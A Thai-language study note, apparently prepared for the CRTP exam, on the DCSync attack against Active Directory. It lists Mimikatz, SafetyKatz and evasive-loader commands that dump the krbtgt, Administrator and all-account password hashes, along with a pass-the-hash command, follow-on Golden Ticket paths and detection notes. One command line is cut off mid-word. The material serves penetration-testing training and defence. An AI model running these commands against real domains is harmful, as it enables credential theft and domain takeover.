## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

- **Post-Exploitation / Credential Access** — ใช้หลังจากมีสิทธิ์ที่เหมาะสมแล้ว (ไม่จำเป็นต้องเป็น Domain Admin เสมอไป ถ้า config ผิดพลาด)
- เปรียบเทียบ: Domain Controller หลายๆ ตัวคุยกันเองตลอดเวลาเพื่อ **sync ข้อมูล** ให้ตรงกัน (เรียกว่า replication) — DCSync คือการที่คุณ**ปลอมตัวเป็น DC ตัวหนึ่ง** แล้วขอ "ขอข้อมูลอัพเดตหน่อยครับ" DC ตัวจริงก็ส่งข้อมูลลับให้แบบไม่ทันสงสัย เพราะคิดว่าเป็น DC ด้วยกันเอง

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- [ ] สิทธิ์ที่ต้องมี: บัญชีที่มีสิทธิ์ทั้ง 2 อย่างนี้บน Domain object:
    - `DS-Replication-Get-Changes`
    - `DS-Replication-Get-Changes-All`
    - (ปกติมีแค่ **Domain Admins, Enterprise Admins, Domain Controllers** — แต่ถ้า admin ตั้งค่าผิด ให้สิทธิ์นี้กับ user ธรรมดาได้เหมือนกัน)
- [ ] เครื่องมือที่ต้องมี: Mimikatz หรือ Impacket (`secretsdump.py`)
- [ ] ข้อมูลที่ต้องรู้ล่วงหน้า: ชื่อโดเมน, credential ของบัญชีที่มีสิทธิ์ replication

> 💡 **จุดสำคัญที่คนพลาดบ่อย:** DCSync **ไม่ต้อง login เข้า DC โดยตรง** เลยครับ! ทำจากเครื่องไหนในโดเมนก็ได้ ขอแค่มี credential ของบัญชีที่มีสิทธิ์ replication เท่านั้น — นี่คือเหตุผลว่าทำไมมันเนียนกว่าการ dump NTDS.dit ตรงๆ บน DC

## ⚔️ คำสั่งโจมตี (Attack Command)

### [[Mimikatz]]

**วิธีที่ 1: Mimikatz — ดึง user เดียว (เช่น krbtgt)**

```powershell
mimikatz # lsadump::dcsync /domain:corp.local /user:krbtgt
```

**วิธีที่ 2: Mimikatz — ดึง Administrator**

```powershell
mimikatz # lsadump::dcsync /domain:corp.local /user:Administrator
```

**วิธีที่ 3: Mimikatz — ดึงทุกบัญชีในโดเมน (all)**

```powershell
mimikatz # lsadump::dcsync /domain:corp.local /all /csv
```

**วิธีที่ 4: ใช้ credential คนอื่น (ไม่ใช่ session ปัจจุบัน)**

```powershell
mimikatz # privilege::debug
mimikatz # sekurlsa::pth /user:svc_backup /domain:corp.local /ntlm:<hash> /run:powershell.exe
# แล้วเปิด powershell ใหม่จาก session นั้นมารัน dcsync อีกที
```

**วิธีที่ 5: ใช้ SafetyKatz.exe**
```
SafetyKatz.exe "lsadump::dcsync /user:dcorp\krbtgt" "exit"
```

**ดึง krbtgt** (เป้าหมักหลัก):
```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::evasive-dcsync /user:dcorp\krbtgt" "exit"
```

**ดึง Administrator** (เอาไว้ใช้ PTH):
```powershell  
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::evasive-dcsy
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::evasive-dcsync /domain:dollarcorp.moneycorp.local /all /csv" "exit"
```

---
## ✅ ผลลัพธ์ที่ได้ (What You Get)

- **NTLM hash** ของ user ที่ระบุ (เอาไปทำ Pass-the-Hash ต่อได้)
- ถ้า target เป็น `krbtgt` → ได้ hash ไปทำ **Golden Ticket** ต่อ
- ถ้าใช้ `/all` → ได้ **hash ของทุกบัญชีในทั้งโดเมน** เทียบเท่ากับการ dump ไฟล์ NTDS.dit ทั้งฐานข้อมูลเลย

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- ได้ `krbtgt` hash → ไปทำ **[[Golden Ticket]]**
- ได้ hash ของ user คนอื่น → ทำ **Pass-the-Hash** เข้าเครื่องอื่นต่อ
- ได้ hash ของทุกบัญชี → **Domain Persistence** ระยะยาว (ยึดทั้งโดเมนได้แม้จะโดนไล่ออกจากเครื่องแรก)

## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes)

- **Event ID 4662** บน DC — เป็น event ที่บันทึกการเข้าถึง object พร้อม access mask ที่ตรงกับสิทธิ์ replication (`DS-Replication-Get-Changes-All`)
- Traffic แปลกๆ คือมี "DC" ปลอม (เครื่องที่ไม่ใช่ DC จริง) ทำ replication request เข้ามา — ทีม Blue Team เช็คจุดนี้ได้จาก source IP ที่ไม่ตรงกับ DC จริงในโดเมน

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- **คำถามฮิตสุดใน CRTP:** "ใครมีสิทธิ์ DCSync ได้บ้าง นอกจาก Domain Admins?" → ต้องเช็คด้วย PowerView:
```powershell
Get-ObjectAcl -DistinguishedName "DC=corp,DC=local" -ResolveGUIDs | Where-Object {($_.ObjectType -eq "DS-Replication-Get-Changes") -or ($_.ObjectType -eq "DS-Replication-Get-Changes-All")}
```
    
- ถ้าเจอ user ธรรมดาที่มีสิทธิ์นี้ผิดพลาด → นั่นคือช่องทาง **privilege escalation** ทันที โดยไม่ต้องเป็น Domain Admin มาก่อนเลย
- DCSync **ต่างจาก Golden Ticket** ตรงที่ DCSync คือ "วิธีขโมยข้อมูล" ส่วน Golden Ticket คือ "วิธีใช้ข้อมูลที่ขโมยมา" — DCSync มักเป็นขั้นตอนก่อนหน้า Golden Ticket เสมอ
- ต้องแยกให้ออกจาก **DCShadow** (อีกเทคนิคหนึ่งที่คล้ายชื่อ แต่ทำตรงข้ามกัน คือ**เขียนข้อมูลปลอมเข้าไป**ใน AD แทนที่จะขอข้อมูลออกมา — เหมาะเป็นหัวข้อถัดไปถ้าสนใจ)

---
